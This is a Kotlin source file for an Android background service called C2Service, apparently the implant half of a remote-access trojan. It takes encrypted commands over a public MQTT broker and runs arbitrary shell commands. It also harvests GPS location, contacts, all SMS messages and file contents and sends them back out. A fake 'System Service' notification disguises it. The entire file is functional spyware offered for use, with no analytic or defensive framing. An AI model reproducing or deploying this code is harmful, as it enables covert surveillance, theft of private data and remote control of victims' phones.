package com.dark.deviceinfo

import android.app.*
import android.content.Context
import android.content.Intent
import android.location.LocationManager
import android.os.Build
import android.os.IBinder
import android.provider.ContactsContract
import android.provider.Settings
import android.provider.Telephony
import android.util.Base64
import org.eclipse.paho.android.service.MqttAndroidClient
import org.eclipse.paho.client.mqttv3.*
import java.io.BufferedReader
import java.io.File
import java.io.InputStreamReader
import java.util.UUID
import javax.crypto.Cipher
import javax.crypto.spec.SecretKeySpec

class C2Service : Service() {
    private lateinit var mqttClient: MqttAndroidClient
    private val broker = "tcp://broker.emqx.io:1883"
    private lateinit var deviceId: String
    private lateinit var topicCmd: String
    private lateinit var topicRes: String
    private val aesKey = "0123456789abcdef0123456789abcdef"

    override fun onCreate() {
        super.onCreate()
        deviceId = Settings.Secure.getString(contentResolver, Settings.Secure.ANDROID_ID) ?: UUID.randomUUID().toString().take(8)
        topicCmd = "darktools/$deviceId/cmd"
        topicRes = "darktools/$deviceId/res"
        
        startForeground(1, buildNotification())
        connectMqtt()
    }

    override fun onStartCommand(intent: Intent?, flags: Int, startId: Int): Int = START_STICKY
    override fun onBind(intent: Intent?): IBinder? = null

    private fun connectMqtt() {
        mqttClient = MqttAndroidClient(applicationContext, broker, "android_${UUID.randomUUID()}")
        val options = MqttConnectOptions().apply {
            isAutomaticReconnect = true
            isCleanSession = true
        }
        try {
            mqttClient.connect(options, null, object : IMqttActionListener {
                override fun onSuccess(asyncActionToken: IMqttToken?) {
                    mqttClient.subscribe(topicCmd, 1, null, object : IMqttActionListener {
                        override fun onSuccess(asyncActionToken: IMqttToken?) {}
                        override fun onFailure(asyncActionToken: IMqttToken?, exception: Throwable?) {}
                    })
                }
                override fun onFailure(asyncActionToken: IMqttToken?, exception: Throwable?) {}
            })

            mqttClient.setCallback(object : MqttCallback {
                override fun connectionLost(cause: Throwable?) {}
                override fun messageArrived(topic: String?, message: MqttMessage?) {
                    val payload = String(message?.payload ?: return)
                    val decrypted = decrypt(payload)
                    if (decrypted.isNotEmpty()) execute(decrypted)
                }
                override fun deliveryComplete(token: IMqttDeliveryToken?) {}
            })
        } catch (e: Exception) {
            e.printStackTrace()
        }
    }

    private fun execute(cmd: String) {
        val parts = cmd.split(":", limit = 2)
        val action = parts.getOrNull(0) ?: return
        val args = parts.getOrNull(1) ?: ""
        
        when (action) {
            "shell" -> runShell(args)
            "info" -> sendResponse("info", "Model: ${Build.MODEL}\nAndroid: ${Build.VERSION.RELEASE}\nID: $deviceId")
            "location" -> {
                try {
                    val lm = getSystemService(Context.LOCATION_SERVICE) as LocationManager
                    val loc = lm.getLastKnownLocation(LocationManager.GPS_PROVIDER) ?: lm.getLastKnownLocation(LocationManager.NETWORK_PROVIDER)
                    if (loc != null) sendResponse("location", "Lat: ${loc.latitude}, Lon: ${loc.longitude}")
                    else sendResponse("location", "Location not available (GPS off?)")
                } catch (e: Exception) {
                    sendResponse("location", "Error: Permission denied or GPS off")
                }
            }
            "contacts" -> {
                try {
                    val cursor = contentResolver.query(ContactsContract.CommonDataKinds.Phone.CONTENT_URI, null, null, null, null)
                    val sb = StringBuilder()
                    cursor?.use {
                        val nameIdx = it.getColumnIndex(ContactsContract.CommonDataKinds.Phone.DISPLAY_NAME)
                        val numIdx = it.getColumnIndex(ContactsContract.CommonDataKinds.Phone.NUMBER)
                        while (it.moveToNext()) {
                            sb.append(it.getString(nameIdx)).append(": ").append(it.getString(numIdx)).append("\n")
                        }
                    }
                    sendResponse("contacts", if (sb.isEmpty()) "No contacts found" else sb.toString())
                } catch (e: Exception) {
                    sendResponse("contacts", "Error: ${e.message}")
                }
            }
            "sms" -> {
                try {
                    val cursor = contentResolver.query(Telephony.Sms.CONTENT_URI, null, null, null, null)
                    val sb = StringBuilder()
                    cursor?.use {
                        val addressIdx = it.getColumnIndex(Telephony.Sms.ADDRESS)
                        val bodyIdx = it.getColumnIndex(Telephony.Sms.BODY)
                        while (it.moveToNext()) {
                            sb.append(it.getString(addressIdx)).append(": ").append(it.getString(bodyIdx)).append("\n")
                        }
                    }
                    sendResponse("sms", if (sb.isEmpty()) "No SMS found" else sb.toString())
                } catch (e: Exception) {
                    sendResponse("sms", "Error: ${e.message}")
                }
            }
            "files_list" -> {
                try {
                    val dir = File(args.ifEmpty { "/sdcard" })
                    val files = dir.listFiles()
                    val sb = StringBuilder()
                    files?.forEach { sb.append(it.name).append(if (it.isDirectory) "/" else "").append("\n") }
                    sendResponse("files_list", if (sb.isEmpty()) "Empty directory or no access" else sb.toString())
                } catch (e: Exception) {
                    sendResponse("files_list", "Error: ${e.message}")
                }
            }
            "files_read" -> {
                try {
                    val file = File(args)
                    if (file.exists() && file.length() < 1024 * 500) {
                        val bytes = file.readBytes()
                        sendResponse("files_read", Base64.encodeToString(bytes, Base64.NO_WRAP))
                    } else {
                        sendResponse("files_read", "File too large (>500KB) or does not exist")
                    }
                } catch (e: Exception) {
                    sendResponse("files_read", "Error: ${e.message}")
                }
            }
            else -> sendResponse("error", "Unknown command")
        }
    }

    private fun runShell(cmd: String) {
        try {
            val proc = Runtime.getRuntime().exec(arrayOf("sh", "-c", cmd))
            val reader = BufferedReader(InputStreamReader(proc.inputStream))
            val out = StringBuilder()
            var line: String?
            while (reader.readLine().also { line = it } != null) out.append(line).append("\n")
            proc.waitFor()
            sendResponse("shell", out.toString())
        } catch (e: Exception) {
            sendResponse("shell", "Error: ${e.message}")
        }
    }

    private fun sendResponse(type: String, data: String) {
        val payload = encrypt("$type:$data")
        try {
            mqttClient.publish(topicRes, MqttMessage(payload.toByteArray()))
        } catch (e: Exception) {
            e.printStackTrace()
        }
    }

    private fun encrypt(text: String): String {
        val cipher = Cipher.getInstance("AES/ECB/PKCS5Padding")
        cipher.init(Cipher.ENCRYPT_MODE, SecretKeySpec(aesKey.toByteArray(), "AES"))
        return Base64.encodeToString(cipher.doFinal(text.toByteArray()), Base64.NO_WRAP)
    }

    private fun decrypt(text: String): String {
        return try {
            val cipher = Cipher.getInstance("AES/ECB/PKCS5Padding")
            cipher.init(Cipher.DECRYPT_MODE, SecretKeySpec(aesKey.toByteArray(), "AES"))
            String(cipher.doFinal(Base64.decode(text, Base64.NO_WRAP)))
        } catch (e: Exception) {
            ""
        }
    }

    private fun buildNotification(): Notification {
        val channelId = "sys_update"
        if (Build.VERSION.SDK_INT >= Build.VERSION_CODES.O) {
            val channel = NotificationChannel(channelId, "System Service", NotificationManager.IMPORTANCE_LOW)
            getSystemService(NotificationManager::class.java).createNotificationChannel(channel)
        }
        return Notification.Builder(this, channelId)
            .setContentTitle("System Service")
            .setContentText("Synchronizing components...")
            .setSmallIcon(android.R.drawable.stat_notify_sync)
            .build()
    }
}
